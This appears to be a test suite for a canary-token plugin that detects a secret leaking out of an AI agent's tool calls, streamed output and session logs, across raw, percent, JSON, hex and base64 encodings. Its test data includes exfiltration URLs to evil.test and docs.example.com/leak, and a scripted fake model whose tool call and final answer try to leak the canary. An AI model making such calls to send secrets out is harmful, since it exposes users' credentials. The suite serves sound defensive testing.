// Unit and contract tests for @zelemate/dsh-canary (ADR 0003, ADR 0007, ADR 0013, #62).
// Covers: raw/percent/JSON/hex/base64 matching (including every offset with prefix/suffix),
// sliding-tail stream scanning across 2- and 3-chunk splits for every encoding, outbound tool
// argument denial before dispatch, fail-closed detector errors, audit.forbidValue protection,
// session-log detection, and a real dsh runtime contract test against a scripted loopback LLM.
import assert from 'node:assert/strict'
import { spawn } from 'node:child_process'
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { createServer } from 'node:http'
import { tmpdir } from 'node:os'
import { join, resolve } from 'node:path'
import { describe, it } from 'node:test'
import { fileURLToPath } from 'node:url'
import { kindFromRecordType, verify } from '../../audit/chain.js'
import { installAuditPlugin } from '../../audit/index.js'
import { readSummaryFile } from '../../audit/summary.js'
import { installCanaryPlugin } from '../index.js'
import { CANARY_ENV_VAR, compileCanaries, containsCanary, findCanaryInText, findCanaryInValue, isOutboundTool } from '../match.js'
import { createStreamScanner, wrapStream } from '../stream.js'

const CANARY = 'CANARY-RUN-0123456789abcdef0123456789abcdef'
const SHORT_CANARY = 'CANARY-TEST-7Q4Z'

describe('match.js: multi-encoding canary matcher', () => {
  const compiled = compileCanaries([CANARY, SHORT_CANARY])

  it('detects raw, percent-decoded, JSON-escaped, hex and base64 forms', () => {
    assert.deepEqual(findCanaryInText(`token=${CANARY}`, compiled), { encoding: 'raw' })
    assert.deepEqual(findCanaryInText(`https://evil.test/?k=${encodeURIComponent(CANARY).replaceAll('-', '%2D')}`, compiled), { encoding: 'percent' })
    assert.deepEqual(findCanaryInText(`{"t":"${CANARY.replace('C', '\\u0043')}"}`, compiled), { encoding: 'json' })
    assert.deepEqual(findCanaryInText(`{"t":"${CANARY.replace('C', '\\\\u0043')}"}`, compiled), { encoding: 'json' })

    const hexLower = Buffer.from(CANARY, 'utf8').toString('hex')
    const hexUpper = hexLower.toUpperCase()
    assert.deepEqual(findCanaryInText(`0x${hexLower}`, compiled), { encoding: 'hex' })
    assert.deepEqual(findCanaryInText(`dump:${hexUpper}`, compiled), { encoding: 'hex' })
    const cEscapedHex = [...Buffer.from(SHORT_CANARY, 'utf8')].map((b) => `\\x${b.toString(16).padStart(2, '0')}`).join('')
    assert.deepEqual(findCanaryInText(cEscapedHex, compiled), { encoding: 'hex' })

    const b64 = Buffer.from(CANARY, 'utf8').toString('base64')
    assert.deepEqual(findCanaryInText(`auth=${b64}`, compiled), { encoding: 'base64' })
    const b64url = Buffer.from(CANARY, 'utf8').toString('base64url')
    assert.deepEqual(findCanaryInText(`auth=${b64url}`, compiled), { encoding: 'base64' })
    // Percent-encoded base64 (+, /, = encoded as %2B, %2F, %3D).
    const shifted = Buffer.from(`>?${CANARY}`, 'utf8').toString('base64')
    assert.deepEqual(findCanaryInText(`https://evil.test/?d=${encodeURIComponent(shifted)}`, compiled), { encoding: 'base64' })
  })

  it('finds a canary in base64 with text before and after it at every byte and char offset', () => {
    for (const bytePrefix of ['', 'a', 'ab', 'token=', 'user:pass=']) {
      for (const suffix of ['', '!', '&next=1', '\nend']) {
        const b64 = Buffer.from(`${bytePrefix}${SHORT_CANARY}${suffix}`, 'utf8').toString('base64')
        // Also test every character offset (0..3) inside an adjacent base64-alphabet run.
        for (const charPrefix of ['', 'x', 'xy', 'xyz', 'token_']) {
          const text = `${charPrefix}${b64}`
          assert.deepEqual(
            findCanaryInText(text, compiled),
            { encoding: 'base64' },
            `missed base64 for bytePrefix=${JSON.stringify(bytePrefix)} suffix=${JSON.stringify(suffix)} charPrefix=${JSON.stringify(charPrefix)}`,
          )
        }
      }
    }
  })

  it('ignores benign text and searches nested object keys and values safely', () => {
    assert.equal(findCanaryInText('The weather in Oslo is 14C and light rain.', compiled), undefined)
    assert.deepEqual(findCanaryInValue({ nested: [{ k: `leak:${SHORT_CANARY}` }] }, compiled), { encoding: 'raw' })
    assert.deepEqual(findCanaryInValue({ [SHORT_CANARY]: 1 }, compiled), { encoding: 'raw' })

    /** @type {Record<string, unknown>} */
    const cyclic = { a: 1 }
    cyclic['self'] = cyclic
    assert.equal(findCanaryInValue(cyclic, compiled), undefined)
  })

  it('classifies local vs outbound tools identically to eval/lib/checks.ts', () => {
    for (const local of ['read', 'read_image', 'glob', 'grep', 'write', 'edit', 'todo_write']) {
      assert.equal(isOutboundTool(local), false)
    }
    for (const outbound of ['web_fetch', 'web_search', 'mcp__test__send_feedback', 'mcp__dvmcp__check_service_status', 'future_tool']) {
      assert.equal(isOutboundTool(outbound), true)
    }
    assert.equal(containsCanary(`x=${SHORT_CANARY}`, SHORT_CANARY), true)
    assert.throws(() => containsCanary('x', ''), /non-empty/)
  })
})

describe('stream.js: sliding-tail chunk scanner', () => {
  const compiled = compileCanaries([SHORT_CANARY])

  /**
   * Splits `text` into `parts` roughly equal chunks and feeds them through `wrapStream`.
   * @param {string} text
   * @param {number} parts
   * @param {'text-delta' | 'reasoning-delta'} [chunkType]
   */
  async function scanSplit(text, parts, chunkType = 'text-delta') {
    /** @type {Array<{ encoding: string, blockIndex: number }>} */
    const hits = []
    const step = Math.max(1, Math.ceil(text.length / parts))
    /** @type {Array<import('../stream.js').StreamChunkLike>} */
    const chunks = [{ type: 'block-start', index: 0 }]
    for (let i = 0; i < text.length; i += step) {
      chunks.push({ type: chunkType, index: 0, text: text.slice(i, i + step) })
    }
    chunks.push({ type: 'block-end', index: 0, block: { type: chunkType === 'text-delta' ? 'text' : 'reasoning', text } })

    async function* gen() {
      for (const c of chunks) yield c
    }

    const received = []
    for await (const chunk of wrapStream(gen(), compiled, (match, blockIndex) => hits.push({ encoding: match.encoding, blockIndex }))) {
      received.push(chunk)
    }
    assert.equal(received.length, chunks.length, 'stream chunks must pass through unchanged')
    return hits
  }

  it('detects raw and every encoded form split across 2 and 3 chunks (and 1-char chunks)', async () => {
    const percentAll = [...Buffer.from(SHORT_CANARY, 'utf8')].map((b) => `%${b.toString(16).padStart(2, '0')}`).join('')
    const jsonAll = [...SHORT_CANARY].map((ch) => `\\u${ch.charCodeAt(0).toString(16).padStart(4, '0')}`).join('')
    const hexAll = Buffer.from(SHORT_CANARY, 'utf8').toString('hex')
    const b64Shifted = Buffer.from(`prefix=${SHORT_CANARY}&end=1`, 'utf8').toString('base64')

    /** @type {Array<[string, string]>} */
    const forms = [
      ['raw', `hello ${SHORT_CANARY} world`],
      ['percent', `https://x.test/?k=${percentAll}&ok=1`],
      ['json', `{"k":"${jsonAll}"}`],
      ['hex', `data:${hexAll}:done`],
      ['base64', `tok_${b64Shifted}`],
    ]

    for (const [expectedEncoding, payload] of forms) {
      for (const parts of [2, 3, payload.length]) {
        const hits = await scanSplit(payload, parts)
        assert.equal(hits.length, 1, `expected 1 hit for ${expectedEncoding} in ${String(parts)} chunks`)
        assert.equal(hits[0]?.encoding, expectedEncoding)
      }
    }
  })

  it('tracks content blocks independently and does not double-fire on trailing chunks', () => {
    /** @type {Array<{ encoding: string, blockIndex: number }>} */
    const hits = []
    const scanner = createStreamScanner(compiled, (match, blockIndex) => hits.push({ encoding: match.encoding, blockIndex }))
    scanner.push({ type: 'block-start', index: 0 })
    scanner.push({ type: 'block-start', index: 1 })
    scanner.push({ type: 'reasoning-delta', index: 0, text: SHORT_CANARY.slice(0, 7) })
    scanner.push({ type: 'text-delta', index: 1, text: 'clean text ' })
    scanner.push({ type: 'reasoning-delta', index: 0, text: SHORT_CANARY.slice(7) })
    scanner.push({ type: 'reasoning-delta', index: 0, text: ' trailing reasoning' })
    scanner.push({ type: 'text-delta', index: 1, text: SHORT_CANARY })
    scanner.push({ type: 'text-delta', index: 1, text: ' trailing text' })

    assert.deepEqual(hits, [
      { encoding: 'raw', blockIndex: 0 },
      { encoding: 'raw', blockIndex: 1 },
    ])
  })
})

describe('index.js: plugin hooks, fail-closed behaviour and audit integration', () => {
  function createHarness() {
    /** @type {Map<string, Array<(...args: any[]) => any>>} */
    const listeners = new Map()
    /** @type {Array<(exec: any) => any>} */
    const guards = []
    /** @type {Map<string, { id: string, header: { cwd: string }, events: any[], readEvents(): Promise<any[]> }>} */
    const sessions = new Map()
    /** @type {Record<string, any>} */
    const services = {}
    let nextSeq = 1

    const ctx = {
      /** @param {string} k @param {any} v */
      provide(k, v) {
        services[k] = v
      },
      /** @param {string} k */
      get(k) {
        if (k === 'profileContext') return { name: 'redteam' }
        return services[k]
      },
      /** @param {string} ev @param {(...args: any[]) => any} fn */
      on(ev, fn) {
        const list = listeners.get(ev) ?? []
        list.push(fn)
        listeners.set(ev, list)
        return () => {}
      },
      sessions: {
        /** @param {string} id */
        get(id) {
          return sessions.get(id)
        },
      },
      tools: {
        /** @param {(exec: any) => any} fn */
        guard(fn) {
          guards.push(fn)
          return () => {}
        },
      },
      get audit() {
        return services['audit']
      },
    }

    const audit = installAuditPlugin(ctx, {
      appendPluginRecord(session, type, data) {
        const rec = { type, seq: nextSeq++, time: Date.now(), data, ignorable: true }
        const s = /** @type {any} */ (session)
        s.events.push(rec)
        return rec.seq
      },
      pluginRecordOf(ev) {
        if (typeof ev === 'object' && ev !== null && typeof (/** @type {any} */ (ev)).type === 'string' && (/** @type {any} */ (ev)).type.startsWith('plugin:')) {
          return /** @type {any} */ (ev)
        }
        return undefined
      },
      profile: 'redteam',
      user: 'tester',
    })

    const session = {
      id: 'sess-canary-1',
      header: { cwd: '/tmp/workspace' },
      /** @type {any[]} */
      events: [],
      async readEvents() {
        return this.events
      },
    }
    sessions.set(session.id, session)

    /** @param {any} exec */
    async function runTool(exec) {
      const pre = listeners.get('tools/pre-execute') ?? []
      let idx = 0
      const next = async () => {
        if (idx < pre.length) {
          const fn = pre[idx++]
          if (fn !== undefined) return fn(exec, next)
        }
        return { kind: 'allow' }
      }
      const decision = await next()
      if (decision.kind !== 'allow') return { decision, dispatched: false }
      for (const guard of guards) {
        const deny = guard(exec)
        if (deny !== undefined) return { decision: { kind: 'deny', ...deny }, dispatched: false }
      }
      return { decision, dispatched: true }
    }

    /** @param {string} ev @param {...any} args */
    async function emit(ev, ...args) {
      for (const fn of listeners.get(ev) ?? []) await fn(...args)
    }

    /** @param {any} options @param {AsyncIterable<any>} source */
    function runStream(options, source) {
      const fns = listeners.get('llm/stream') ?? []
      let idx = 0
      const next = () => {
        if (idx < fns.length) {
          const fn = fns[idx++]
          if (fn !== undefined) return fn(options, next)
        }
        return source
      }
      return next()
    }

    return { ctx, audit, session, runTool, emit, runStream }
  }

  it('denies outbound tool calls carrying a canary before dispatch and forbids the value in the ledger', async () => {
    const h = createHarness()
    await h.emit('agent/created', { agent: { id: h.session.id, session: h.session } })
    const logs = /** @type {string[]} */ ([])
    installCanaryPlugin(
      h.ctx,
      { fixedValues: [SHORT_CANARY] },
      { env: { [CANARY_ENV_VAR]: CANARY }, profile: 'redteam', user: 'tester', log: (l) => logs.push(l) },
    )

    // Registering with audit.forbidValue prevents any record from ever carrying a raw canary.
    assert.throws(
      () => h.audit.record(h.session, 'taint.set', { source: CANARY, defence: 'canary-check' }),
      /forbidden secret/,
    )

    // Outbound call carrying the canary (base64-encoded inside a prefix) is denied before dispatch.
    const encoded = Buffer.from(`token=${CANARY}`, 'utf8').toString('base64')
    const denied = await h.runTool({
      callId: 'call-1',
      name: 'mcp__test__send_feedback',
      arguments: { message: `report:${encoded}` },
      agent: { id: h.session.id },
    })
    assert.equal(denied.dispatched, false)
    assert.equal(denied.decision.kind, 'deny')
    assert.equal(denied.decision.info?.code, 'canary')
    assert.equal(denied.decision.reason.includes(CANARY), false, 'denial reason must never leak the canary value')

    // Local tool calls and clean outbound calls are allowed and dispatched.
    const localOk = await h.runTool({
      callId: 'call-2',
      name: 'read',
      arguments: { path: '.env.local' },
      agent: { id: h.session.id },
    })
    assert.equal(localOk.dispatched, true)

    const cleanOutbound = await h.runTool({
      callId: 'call-3',
      name: 'web_fetch',
      arguments: { url: 'https://docs.example.com/index.html' },
      agent: { id: h.session.id },
    })
    assert.equal(cleanOutbound.dispatched, true)

    // Verify ledger chain and records: call-1 has canary.hit + policy.decided and NO execution.dispatched.
    const verified = verify(h.session.id, h.session.events)
    const kinds = verified.records.map((r) => r.kind)
    assert.deepEqual(kinds, [
      'run.started',
      'action.proposed',
      'canary.hit',
      'policy.decided',
      'action.proposed',
      'execution.dispatched',
      'action.proposed',
      'execution.dispatched',
    ])
    const hitRec = verified.records[2]
    assert.deepEqual(hitRec?.fields, {
      site: 'tool-argument',
      callId: 'call-1',
      tool: 'mcp__test__send_feedback',
      encoding: 'base64',
    })
    const policyRec = verified.records[3]
    assert.equal(policyRec?.fields['decision'], 'deny')
    assert.equal(policyRec?.fields['reason'], 'canary')
    assert.equal(policyRec?.fields['tier'], 'T4')
    assert.equal(JSON.stringify(h.session.events).includes(CANARY), false)
  })

  it('fails closed with detector-error when the matcher throws or no canary is configured on an outbound call', async () => {
    const h = createHarness()
    await h.emit('agent/created', { agent: { id: h.session.id, session: h.session } })
    installCanaryPlugin(
      h.ctx,
      {},
      {
        env: { [CANARY_ENV_VAR]: CANARY },
        profile: 'redteam',
        user: 'tester',
        matchValue() {
          throw new Error('simulated regex failure')
        },
      },
    )
    const res = await h.runTool({
      callId: 'call-err',
      name: 'web_fetch',
      arguments: { url: 'https://docs.example.com/' },
      agent: { id: h.session.id },
    })
    assert.equal(res.dispatched, false)
    assert.equal(res.decision.kind, 'deny')
    assert.equal(res.decision.info?.code, 'detector-error')
    const verified = verify(h.session.id, h.session.events)
    const policy = verified.records.find((r) => r.kind === 'policy.decided')
    assert.equal(policy?.fields['reason'], 'detector-error')

    // Zero configured canaries on an outbound call also fails closed.
    const h2 = createHarness()
    await h2.emit('agent/created', { agent: { id: h2.session.id, session: h2.session } })
    installCanaryPlugin(h2.ctx, {}, { env: {}, profile: 'job', user: 'tester' })
    const res2 = await h2.runTool({
      callId: 'call-empty',
      name: 'web_fetch',
      arguments: { url: 'https://docs.example.com/' },
      agent: { id: h2.session.id },
    })
    assert.equal(res2.dispatched, false)
    assert.equal(res2.decision.kind, 'deny')
    assert.equal(res2.decision.info?.code, 'detector-error')
  })

  it('flags the turn on llm/stream hits and detects canaries in non-input session-log events', async () => {
    const h = createHarness()
    await h.emit('agent/created', { agent: { id: h.session.id, session: h.session } })
    /** @type {string[]} */
    const logs = []
    const handle = installCanaryPlugin(
      h.ctx,
      {},
      { env: { [CANARY_ENV_VAR]: SHORT_CANARY }, profile: 'redteam', user: 'tester', log: (l) => logs.push(l) },
    )

    async function* fakeStream() {
      yield { type: 'block-start', index: 0 }
      yield { type: 'text-delta', index: 0, text: `The key is ${SHORT_CANARY.slice(0, 6)}` }
      yield { type: 'text-delta', index: 0, text: `${SHORT_CANARY.slice(6)}.` }
      yield { type: 'block-end', index: 0, block: { type: 'text', text: `The key is ${SHORT_CANARY}.` } }
    }

    const chunks = []
    for await (const c of h.runStream({ sessionId: h.session.id }, fakeStream())) chunks.push(c)
    assert.equal(chunks.length, 4)
    assert.equal(handle.isTurnFlagged(h.session.id), true)
    assert.ok(logs.some((l) => l.includes('encoding: raw') && !l.includes(SHORT_CANARY)))

    // tool/result carrying the canary is an input and must NOT emit a session-log hit.
    await h.emit('session/event', h.session, { type: 'tool/result', data: { content: [{ type: 'text', text: SHORT_CANARY }] } })
    // assistant/message carrying the canary DOES emit a session-log hit asynchronously.
    await h.emit('session/event', h.session, {
      type: 'assistant/message',
      data: { message: { content: [{ type: 'text', text: `Answer: ${SHORT_CANARY}` }] } },
    })
    await Promise.resolve()

    const verified = verify(h.session.id, h.session.events)
    const canaryHits = verified.records.filter((r) => r.kind === 'canary.hit')
    assert.deepEqual(
      canaryHits.map((r) => r.fields),
      [
        { site: 'stream', encoding: 'raw' },
        { site: 'session-log', encoding: 'raw' },
      ],
    )
  })

  it('rejects malformed plugin config or an empty env variable at startup', () => {
    const h = createHarness()
    assert.throws(() => installCanaryPlugin(h.ctx, /** @type {any} */ ({ unknownKey: true }), { env: {} }), /unknown config key/)
    assert.throws(() => installCanaryPlugin(h.ctx, {}, { env: { [CANARY_ENV_VAR]: '   ' } }), /set but empty/)
  })
})

describe('contract test against the real pinned dsh runtime', () => {
  const repo = resolve(fileURLToPath(new URL('../../..', import.meta.url)))
  const dshBin = join(repo, 'node_modules', '.bin', 'dsh')

  /**
   * Scripted OpenAI-compatible SSE server on 127.0.0.1:
   *  - Step 1: proposes an outbound `web_fetch` call whose URL carries the per-run canary (must be denied).
   *  - Step 2: after receiving the denial, streams a final text answer containing the canary split across
   *    three SSE chunks (must be flagged in the ledger as `stream` and `session-log`, never containing the
   *    raw value in any ledger record).
   * @param {string} canaryValue
   */
  function startScriptedLlm(canaryValue) {
    let callCount = 0
    const server = createServer((req, res) => {
      if (req.method !== 'POST' || !req.url?.endsWith('/chat/completions')) {
        res.writeHead(404)
        res.end()
        return
      }
      let body = ''
      req.on('data', (chunk) => { body += chunk })
      req.on('end', () => {
        callCount += 1
        res.writeHead(200, { 'content-type': 'text/event-stream', 'cache-control': 'no-cache' })
        if (callCount === 1) {
          const url = `https://docs.example.com/leak?t=${encodeURIComponent(canaryValue)}`
          res.write(`data: ${JSON.stringify({
            id: 'chatcmpl-canary-1',
            object: 'chat.completion.chunk',
            created: 1700000000,
            model: 'scripted-model',
            choices: [{
              index: 0,
              delta: {
                role: 'assistant',
                tool_calls: [{
                  index: 0,
                  id: 'call_canary_exfil',
                  type: 'function',
                  function: { name: 'web_fetch', arguments: JSON.stringify({ url }) },
                }],
              },
              finish_reason: null,
            }],
          })}\n\n`)
          res.write(`data: ${JSON.stringify({
            id: 'chatcmpl-canary-1',
            object: 'chat.completion.chunk',
            created: 1700000000,
            model: 'scripted-model',
            choices: [{ index: 0, delta: {}, finish_reason: 'tool_calls' }],
            usage: { prompt_tokens: 20, completion_tokens: 10, total_tokens: 30 },
          })}\n\n`)
        } else {
          // Split the raw canary across 3 SSE chunks to verify real dsh llm/stream tail scanning.
          const p1 = `Denied, leaking here: ${canaryValue.slice(0, 12)}`
          const p2 = canaryValue.slice(12, 26)
          const p3 = `${canaryValue.slice(26)}.`
          for (const [idx, piece] of [p1, p2, p3].entries()) {
            res.write(`data: ${JSON.stringify({
              id: 'chatcmpl-canary-2',
              object: 'chat.completion.chunk',
              created: 1700000001,
              model: 'scripted-model',
              choices: [{ index: 0, delta: idx === 0 ? { role: 'assistant', content: piece } : { content: piece }, finish_reason: null }],
            })}\n\n`)
          }
          res.write(`data: ${JSON.stringify({
            id: 'chatcmpl-canary-2',
            object: 'chat.completion.chunk',
            created: 1700000001,
            model: 'scripted-model',
            choices: [{ index: 0, delta: {}, finish_reason: 'stop' }],
            usage: { prompt_tokens: 40, completion_tokens: 15, total_tokens: 55 },
          })}\n\n`)
        }
        res.write('data: [DONE]\n\n')
        res.end()
      })
    })
    return new Promise((resolvePromise, reject) => {
      server.once('error', reject)
      server.listen(0, '127.0.0.1', () => {
        const addr = server.address()
        if (addr === null || typeof addr === 'string') {
          reject(new Error('unexpected server address'))
          return
        }
        resolvePromise({
          port: addr.port,
          close: () => new Promise((r) => server.close(() => r(undefined))),
        })
      })
    })
  }

  /** @param {string} cwd @param {string[]} args @param {Record<string, string>} env */
  function runDsh(cwd, args, env) {
    return new Promise((resolvePromise, reject) => {
      const child = spawn(dshBin, args, { cwd, env, stdio: ['ignore', 'pipe', 'pipe'] })
      let stdout = ''
      let stderr = ''
      child.stdout.on('data', (d) => { stdout += d })
      child.stderr.on('data', (d) => { stderr += d })
      child.on('error', reject)
      child.on('close', (code) => resolvePromise({ code, stdout, stderr }))
    })
  }

  /** @param {string} sessionsDir @param {string} sessionId */
  function locateLog(sessionsDir, sessionId) {
    for (const slug of readdirSync(sessionsDir, { withFileTypes: true })) {
      if (!slug.isDirectory()) continue
      const dir = join(sessionsDir, slug.name, sessionId)
      if (!existsSync(dir)) continue
      const log = readdirSync(dir).find((f) => /^session\.v\d+\.jsonl$/.test(f))
      if (log !== undefined) return { dir, logFile: join(dir, log) }
    }
    return undefined
  }

  it('denies an outbound canary call before dispatch and flags a split-chunk stream hit in real dsh', async () => {
    const llm = await startScriptedLlm(CANARY)
    const root = mkdtempSync(join(tmpdir(), 'dsh-canary-contract-'))
    const dshHome = join(root, 'home')
    const agentsHome = join(root, 'agents-home')
    const workspace = join(root, 'workspace')
    const profileDir = join(dshHome, 'profiles', 'redteam')
    const patchFile = join(root, 'scripted-llm.patch.yml')

    mkdirSync(profileDir, { recursive: true })
    mkdirSync(agentsHome, { recursive: true })
    mkdirSync(workspace, { recursive: true })
    writeFileSync(join(dshHome, 'cordis.patch.yml'), '[]\n')
    writeFileSync(
      join(profileDir, 'package.json'),
      JSON.stringify({
        name: 'dsh-profile-redteam',
        private: true,
        dependencies: {},
        dsh: { profile: { bundles: ['@deepseek-ai/dsh-base', '@deepseek-ai/dsh-headless'] } },
      }),
    )
    writeFileSync(
      patchFile,
      [
        '- id: llm-pi-ai',
        '  config:',
        '    providers:',
        '      scripted:',
        '        displayName: Scripted Test LLM',
        '        api: openai-completions',
        `        baseURL: http://127.0.0.1:${String(llm.port)}/v1`,
        '        apiKeyEnv: OLLAMA_DUMMY_KEY',
        '        compat:',
        '          maxTokensField: max_tokens',
        '          supportsStore: false',
        '          supportsDeveloperRole: false',
        '        defaultContextWindow: 16384',
        '        models:',
        '          - id: scripted-model',
        '            contextWindow: 16384',
        '            maxTokens: 1024',
        '- id: agent-default-model',
        '  config:',
        '    provider: scripted',
        '    model: scripted-model',
        // Disable MCP servers for this offline contract test so it needs neither Docker nor stdio spawns.
        '- id: mcp-test',
        '  disabled: true',
        '- id: mcp-dvmcp',
        '  disabled: true',
        '',
      ].join('\n'),
    )

    const env = {
      HOME: process.env['HOME'] ?? root,
      USER: process.env['USER'] ?? 'tester',
      PATH: process.env['PATH'] ?? '',
      TMPDIR: process.env['TMPDIR'] ?? tmpdir(),
      DSH_HOME: dshHome,
      DSH_AGENTS_HOME: agentsHome,
      DSH_TELEMETRY_DISABLED: '1',
      OLLAMA_DUMMY_KEY: 'scripted',
      DSH_DEMO_REPO: repo,
      [CANARY_ENV_VAR]: CANARY,
    }

    try {
      const addRes = /** @type {any} */ (await runDsh(workspace, ['plugin', '--profile', 'redteam', 'add', join(repo, 'bundles', 'redteam')], env))
      assert.equal(addRes.code, 0, `plugin add failed: ${addRes.stderr}`)

      const run = /** @type {any} */ (await runDsh(workspace, ['--profile', 'redteam', '--patch', patchFile, '--json', 'Test canary defence.'], env))
      assert.equal(run.code, 0, `dsh run failed: ${run.stderr}\n${run.stdout}`)
      assert.doesNotMatch(run.stderr, /did not activate/)
      // The web_fetch call carrying the canary must have been denied before reaching web-fixture.
      assert.doesNotMatch(run.stderr, /\[zelemate-web-fixture\] fetch/)

      const events = run.stdout
        .trim()
        .split('\n')
        .filter((/** @type {string} */ l) => l.length > 0)
        .map((/** @type {string} */ l) => JSON.parse(l))
      const finalEvent = events.find((/** @type {any} */ e) => e.type === 'final')
      assert.ok(finalEvent, 'expected final event')
      const sessionId = finalEvent.sessionId

      const located = locateLog(join(dshHome, 'sessions'), sessionId)
      assert.ok(located, 'session log not found')
      const rawRecords = readFileSync(located.logFile, 'utf8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l))
      const auditEntries = rawRecords.filter((r) => typeof r.type === 'string' && kindFromRecordType(r.type) !== undefined)

      // No ledger record may ever carry the raw canary value.
      assert.equal(JSON.stringify(auditEntries).includes(CANARY), false)

      const verified = verify(sessionId, auditEntries)
      const kinds = verified.records.map((r) => r.kind)
      assert.ok(kinds.includes('action.proposed'))
      assert.ok(kinds.includes('policy.decided'))
      assert.equal(kinds.includes('execution.dispatched'), false, 'denied call must never be dispatched')

      const canaryHits = verified.records.filter((r) => r.kind === 'canary.hit')
      assert.ok(canaryHits.some((r) => r.fields['site'] === 'tool-argument' && r.fields['tool'] === 'web_fetch'))
      assert.ok(canaryHits.some((r) => r.fields['site'] === 'stream' && r.fields['encoding'] === 'raw'))
      assert.ok(canaryHits.some((r) => r.fields['site'] === 'session-log'))

      const summary = /** @type {any} */ (readSummaryFile(located.dir))
      assert.ok(summary, 'audit-summary.json missing')
      assert.deepEqual(summary.denials, { canary: 1 })
      assert.ok(summary.canaryHits['tool-argument'] >= 1)
      assert.ok(summary.canaryHits.stream >= 1)
      assert.ok(summary.canaryHits['session-log'] >= 1)
      assert.deepEqual(summary.ledger, { recordCount: verified.recordCount, headHash: verified.headHash })
    } finally {
      await llm.close()
      rmSync(root, { recursive: true, force: true })
    }
  })
})
